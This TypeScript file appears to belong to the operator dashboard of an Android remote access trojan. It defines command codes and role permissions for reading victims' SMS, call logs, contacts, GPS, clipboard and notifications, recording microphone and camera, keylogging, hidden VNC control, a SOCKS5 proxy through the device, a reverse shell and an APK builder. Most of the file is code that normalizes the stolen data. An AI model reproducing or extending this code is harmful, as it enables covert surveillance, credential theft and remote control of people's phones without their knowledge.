export const CMD = {
  FILES: '0xFI',
  SMS: '0xSM',
  CALLS: '0xCL',
  CONTACTS: '0xCO',
  MIC: '0xMI',
  LOCATION: '0xLO',
  WIFI: '0xWI',
  PERMISSIONS: '0xPM',
  APPS: '0xIN',
  PERM_CHECK: '0xGP',
  CAMERA: '0xCA',
  CLIPBOARD: '0xCB',
  NOTIFICATIONS: '0xNO',
  FASON: '0xFM',
  INFO: '0xIF',
  SCREEN: '0xSC',
  SCREEN_CTRL: '0xST',
  KEYLOGGER: '0xKL',
  WEBRTC_OFFER: '0xWO',
  WEBRTC_ANSWER: '0xWA',
  WEBRTC_ICE: '0xWC',
  HVNC: '0xHV',
  HVNC_CTRL: '0xHC',
  HVNC_OFFER: '0xHO',
  HVNC_ANSWER: '0xHA',
  HVNC_ICE: '0xHI',
  PROXY: '0xPY',
  SHELL: '0xSH',
} as const;

export type CmdType = typeof CMD[keyof typeof CMD];
export type UserRole = 'admin' | 'user';

export type Permission =
  | 'dashboard:view'
  | 'device:view'
  | 'device:sms'
  | 'device:calls'
  | 'device:contacts'
  | 'device:gps'
  | 'device:camera'
  | 'device:mic'
  | 'device:files'
  | 'device:wifi'
  | 'device:clipboard'
  | 'device:notifications'
  | 'device:permissions'
  | 'device:apps'
  | 'device:fason'
  | 'device:screen'
  | 'device:hvnc'
  | 'device:keylogger'
  | 'device:proxy'
  | 'device:shell'
  | 'device:command'
  | 'device:delete'
  | 'builder:access'
  | 'logs:view'
  | 'logs:clear'
  | 'users:manage'
  | 'settings:view'
  | 'settings:edit'
  | 'stats:view'
  | 'files:download';

export const ALL_PERMISSIONS: Permission[] = [
  'dashboard:view', 'device:view',
  'device:sms', 'device:calls', 'device:contacts', 'device:gps',
  'device:camera', 'device:mic', 'device:files', 'device:wifi',
  'device:clipboard', 'device:notifications', 'device:permissions',
  'device:apps', 'device:fason', 'device:screen', 'device:hvnc', 'device:keylogger', 'device:proxy', 'device:shell', 'device:command', 'device:delete',
  'builder:access', 'logs:view', 'logs:clear', 'users:manage',
  'settings:view', 'settings:edit', 'stats:view', 'files:download',
];

export const DEFAULT_USER_PERMISSIONS: Permission[] = [
  'dashboard:view', 'device:view',
  'device:sms', 'device:calls', 'device:contacts', 'device:gps',
  'device:camera', 'device:mic', 'device:files', 'device:wifi',
  'device:clipboard', 'device:notifications', 'device:permissions',
  'device:apps', 'device:fason', 'device:hvnc', 'device:keylogger', 'device:command',
  'logs:view', 'settings:view',
];

// Matches backend PERMISSION_GROUPS for UI categorization
export const PERMISSION_GROUPS = [
  {
    label: '设备功能',
    icon: 'Smartphone' as const,
    permissions: [
      { key: 'dashboard:view' as Permission, label: '查看仪表板', description: '访问主仪表板' },
      { key: 'device:view' as Permission, label: '查看设备', description: '查看设备列表和基本信息' },
      { key: 'device:sms' as Permission, label: '短信', description: '访问短信消息' },
      { key: 'device:calls' as Permission, label: '通话记录', description: '访问通话记录' },
      { key: 'device:contacts' as Permission, label: '联系人', description: '访问联系人列表' },
      { key: 'device:gps' as Permission, label: 'GPS 追踪', description: 'GPS 位置追踪' },
      { key: 'device:camera' as Permission, label: '相机', description: '相机拍摄' },
      { key: 'device:mic' as Permission, label: '麦克风', description: '麦克风录音' },
      { key: 'device:files' as Permission, label: '文件', description: '文件浏览器访问' },
      { key: 'device:wifi' as Permission, label: 'WiFi', description: 'WiFi 网络数据' },
      { key: 'device:clipboard' as Permission, label: '剪贴簿', description: '剪贴簿数据' },
      { key: 'device:notifications' as Permission, label: '通知', description: '设备通知' },
      { key: 'device:permissions' as Permission, label: '应用权限', description: '查看应用权限' },
      { key: 'device:apps' as Permission, label: '已安装应用', description: '查看已安装应用' },
      { key: 'device:fason' as Permission, label: '亚太科技管理', description: '亚太科技应用程序管理' },
      { key: 'device:screen' as Permission, label: '实时屏幕', description: '实时屏幕流和远程控制' },
      { key: 'device:hvnc' as Permission, label: 'HVNC', description: '隐藏虚拟显示控制' },
      { key: 'device:keylogger' as Permission, label: '键盘记录', description: '查看捕获的按键数据' },
      { key: 'device:proxy' as Permission, label: 'SOCKS5 代理', description: '通过设备进行网络代理隧道' },
      { key: 'device:shell' as Permission, label: '反向 Shell', description: '远程 Shell 命令执行' },
      { key: 'device:command' as Permission, label: '发送命令', description: '向设备发送命令' },
      { key: 'device:delete' as Permission, label: '删除设备', description: '删除设备及其数据' },
    ],
  },
  {
    label: '系统',
    icon: 'Settings' as const,
    permissions: [
      { key: 'builder:access' as Permission, label: 'APK 构建器', description: '构建和下载 APK 文件' },
      { key: 'logs:view' as Permission, label: '查看日志', description: '查看系统日志' },
      { key: 'logs:clear' as Permission, label: '清除日志', description: '删除所有系统日志' },
      { key: 'users:manage' as Permission, label: '管理用户', description: '创建、编辑、删除用户和权限' },
      { key: 'settings:view' as Permission, label: '查看设置', description: '查看系统配置' },
      { key: 'settings:edit' as Permission, label: '编辑设置', description: '修改系统配置' },
      { key: 'stats:view' as Permission, label: '查看统计', description: '访问系统统计' },
      { key: 'files:download' as Permission, label: '下载文件', description: '从设备下载照片、录音和文件' },
    ],
  },
];

// ─── Device Outlet Context ────────────────────────────────────

export interface DeviceOutletContext {
  client: ClientDevice | null;
  clientId: string;
  loadClient: () => void;
  online: boolean;
}

// ─── Core Domain Types ────────────────────────────────────────

export interface ClientDevice {
  id: string; ip: string; country: string | null; city: string | null;
  timezone: string | null; deviceModel: string | null; deviceBrand: string | null;
  deviceVersion: string | null; online: boolean; firstSeen: string; lastSeen: string;
  reconnectCount: number; fasonHidden: boolean; cameraPermission: boolean;
  currentPath: string; gpsInterval: number;
}

export interface DashboardData {
  onlineClients: ClientDevice[]; offlineClients: ClientDevice[];
  stats: { totalClients: number; onlineClients: number; offlineClients: number; totalLogs: number; todayLogs: number; totalUsers: number; totalAdmins: number; uptime: number; memoryUsage: number; };
}

export interface DeviceInfo {
  model?: string; brand?: string; version?: string; sdk?: string;
  battery?: { level: number; charging: boolean; health: string };
  memory?: { total: number; used: number; free: number };
  storage?: { total: number; used: number; free: number };
  network?: { type: string; subtype: string; carrier: string };
  screen?: { width: number; height: number; density: number };
  phone?: { imei: string; number: string; network: string };
}

export interface ClientFile { id: number; originalName: string; mimeType: string | null; fileSize: number | null; createdAt: string | null; }
export interface LogEntry { id: number; type: string; category: string; message: string; details: string | null; created_at: string; }

export interface ServerConfig {
  port: number; debug: boolean;
  limits?: Record<string, unknown>;
  socket: Record<string, unknown>;
  rateLimit: { windowMs: number; maxRequests: number };
  build: { timeout: number };
  security: { sessionTimeout: number; loginAttempts: number; loginLockout: number };
  logger: Record<string, unknown>;
}

export interface ApiResponse<T = unknown> { success: boolean; data?: T; error?: string; message?: string; }

export interface AuthUser {
  id: number;
  username: string;
  email: string;
  role: UserRole;
  permissions: Permission[];
}

export interface UserItem {
  id: number;
  username: string;
  email: string;
  role: UserRole;
  permissions: Permission[];
  isDefault: number;
  createdAt: string;
  lastLogin: string | null;
}

// --- Device Data Type Interfaces (Normalized) ---
// Dual-field properties from backend are normalized here.
// The `extractData` function in each page component maps
// raw backend data to these normalized interfaces.

export interface SmsMessage {
  /** Sender/recipient address (normalized from address|from) */
  address: string;
  /** Message body (normalized from body|message) */
  body: string;
  /** Timestamp string (normalized from date|time) */
  date: string;
  /** SMS type: 1=Received, 2=Sent */
  type: number;
}

export interface CallRecord {
  /** Call type: 1=Incoming, 2=Outgoing, 3=Missed */
  type: number;
  /** Phone number (normalized from number|phone) */
  number: string;
  /** Contact name (normalized from name|cachedName) */
  name: string;
  /** Call duration in seconds */
  duration: number;
  /** Timestamp string (normalized from date|time) */
  date: string;
}

export interface ContactEntry {
  /** Contact name (normalized from name|displayName) */
  name: string;
  /** Phone number (normalized from number|phone) */
  number: string;
  type: string;
}

export interface GpsLocation {
  latitude: number;
  longitude: number;
  accuracy?: number;
  speed?: number;
  provider?: string;
  /** Timestamp (normalized from time|timestamp) */
  time: string;
}

export interface CameraDevice {
  id?: number;
  name?: string;
}

export interface WifiNetwork {
  /** Network name (normalized from ssid|SSID) */
  ssid: string;
  /** Access point MAC (normalized from bssid|BSSID) */
  bssid: string;
  /** Signal level in dBm */
  level?: number;
  /** Security type (normalized from security|capabilities) */
  security: string;
  frequency?: number;
}

export interface ClipboardEntry {
  /** Clipboard text (normalized from text|content) */
  text: string;
  /** Character length */
  length: number;
  label?: string;
  mimeType?: string;
  /** Timestamp (normalized from timestamp|time) */
  timestamp: string;
}

export interface NotificationEntry {
  appName?: string;
  title?: string;
  content?: string;
  timestamp?: string;
  ongoing?: boolean;
  clearable?: boolean;
  category?: string;
  initial?: boolean;
}

export interface PermissionEntry {
  /** Permission name (normalized from permission|name) */
  name: string;
  allowed?: boolean;
}

export interface AppEntry {
  /** App display name (normalized from name|appName) */
  name: string;
  /** Package identifier (normalized from packageName|package) */
  packageName: string;
  /** Whether this is a system app (normalized from systemApp|isSystem) */
  isSystem: boolean;
}

export interface FileEntry {
  name: string;
  /** Whether this is a directory (normalized from isDir|isDirectory) */
  isDir: boolean;
  path: string;
  size?: number;
  lastModified?: number | string;
  date?: string;
}

export interface KeystrokeEntry {
  type: 'live' | 'offline' | 'history';
  eventType?: string;
  pkg?: string;
  cls?: string;
  viewId?: string;
  text?: string;
  extra?: string;
  content?: string;
  timestamp: string;
}

export interface NotificationStatus {
  enabled: boolean;
  connected: boolean;
}

// --- Normalization helpers for extractData ---

/** Safely extract a list from raw API data, with runtime Array check */
export function extractList<T>(raw: unknown): T[] {
  return Array.isArray(raw) ? raw : [];
}

/** Pick first non-null/undefined value from candidates */
export function coalesce(...values: (unknown)[]): string {
  for (const v of values) {
    if (v != null && v !== '') return String(v);
  }
  if (import.meta.env.DEV) {
    console.warn('[normalize] coalesce found no value among:', values);
  }
  return '';
}

/** Normalize raw SMS data from backend */
export function normalizeSmsList(raw: unknown[]): SmsMessage[] {
  return raw.map((item) => {
    const r = item as Record<string, unknown>;
    return {
      address: coalesce(r.address, r.from),
      body: coalesce(r.body, r.message),
      date: coalesce(r.date, r.time),
      type: typeof r.type === 'number' ? r.type : 0,
    };
  });
}

/** Normalize raw call data from backend */
export function normalizeCallList(raw: unknown[]): CallRecord[] {
  return raw.map((item) => {
    const r = item as Record<string, unknown>;
    return {
      type: typeof r.type === 'number' ? r.type : 0,
      number: coalesce(r.number, r.phone),
      name: coalesce(r.name, r.cachedName),
      duration: typeof r.duration === 'number' ? r.duration : parseInt(String(r.duration), 10) || 0,
      date: coalesce(r.date, r.time),
    };
  });
}

/** Normalize raw contact data from backend */
export function normalizeContactList(raw: unknown[]): ContactEntry[] {
  return raw.map((item) => {
    const r = item as Record<string, unknown>;
    return {
      name: coalesce(r.name, r.displayName),
      number: coalesce(r.number, r.phone),
      type: coalesce(r.type),
    };
  });
}

/** Normalize raw WiFi data from backend */
export function normalizeWifiList(raw: unknown[]): WifiNetwork[] {
  return raw.map((item) => {
    const r = item as Record<string, unknown>;
    return {
      ssid: coalesce(r.ssid, r.SSID),
      bssid: coalesce(r.bssid, r.BSSID),
      level: typeof r.level === 'number' ? r.level : undefined,
      security: coalesce(r.security, r.capabilities),
      frequency: typeof r.frequency === 'number' ? r.frequency : undefined,
    };
  });
}

/** Normalize raw clipboard data from backend */
export function normalizeClipboardList(raw: unknown[]): ClipboardEntry[] {
  return raw.map((item) => {
    const r = item as Record<string, unknown>;
    return {
      text: coalesce(r.text, r.content),
      length: typeof r.length === 'number' ? r.length : String(r.text || r.content || '').length,
      label: coalesce(r.label) || undefined,
      mimeType: coalesce(r.mimeType) || undefined,
      timestamp: coalesce(r.timestamp, r.time),
    };
  });
}

/** Normalize raw permission data from backend */
export function normalizePermissionList(raw: unknown[]): PermissionEntry[] {
  return raw.map((item) => {
    const r = item as Record<string, unknown>;
    return {
      name: coalesce(r.permission, r.name),
      allowed: !!r.allowed,
    };
  });
}

/** Normalize raw app data from backend */
export function normalizeAppList(raw: unknown[]): AppEntry[] {
  return raw.map((item) => {
    const r = item as Record<string, unknown>;
    return {
      name: coalesce(r.name, r.appName),
      packageName: coalesce(r.packageName, r.package),
      isSystem: !!(r.systemApp || r.isSystem),
    };
  });
}

/** Normalize raw keystroke data from backend */
export function normalizeKeystrokeList(raw: unknown[]): KeystrokeEntry[] {
  return raw.map((item) => {
    const r = item as Record<string, unknown>;
    // Format timestamp: Android gửi epoch millis (number), backend có thể lưu dạng ISO string
    const tsRaw = r.timestamp ?? r.ts;
    const timestamp = formatTimestamp(tsRaw);
    return {
      type: (r.type === 'offline' ? 'offline' : r.type === 'history' ? 'history' : 'live') as 'live' | 'offline' | 'history',
      eventType: String(r.eventType || ''),
      pkg: String(r.pkg || ''),
      cls: String(r.cls || ''),
      viewId: String(r.viewId || ''),
      text: String(r.txt || r.text || ''),
      extra: String(r.extra || ''),
      content: String(r.content || ''),
      timestamp,
    };
  });
}

/** Format timestamp value (epoch millis number, ISO string, hoặc date string) thành chuỗi ngày giờ đọc được */
function formatTimestamp(value: unknown): string {
  if (value == null || value === '') return '';
  // Nếu là số (epoch millis)
  if (typeof value === 'number') {
    try {
      return new Date(value).toLocaleString();
    } catch {
      return String(value);
    }
  }
  const str = String(value);
  // Nếu là epoch millis dạng string (chỉ chứa số)
  if (/^\d{10,13}$/.test(str)) {
    try {
      const ms = str.length === 10 ? Number(str) * 1000 : Number(str);
      return new Date(ms).toLocaleString();
    } catch {
      return str;
    }
  }
  // Nếu là ISO string hoặc date string khác
  try {
    const d = new Date(str);
    if (!isNaN(d.getTime())) {
      return d.toLocaleString();
    }
  } catch {}
  return str;
}

/** Normalize raw file data from backend */
export function normalizeFileList(raw: unknown[]): FileEntry[] {
  return raw.map((item) => {
    const r = item as Record<string, unknown>;
    return {
      name: coalesce(r.name),
      isDir: !!(r.isDirectory || r.isDir),
      path: coalesce(r.path),
      size: typeof r.size === 'number' ? r.size : undefined,
      lastModified: r.lastModified as number | string | undefined,
      date: coalesce(r.date) || undefined,
    };
  });
}
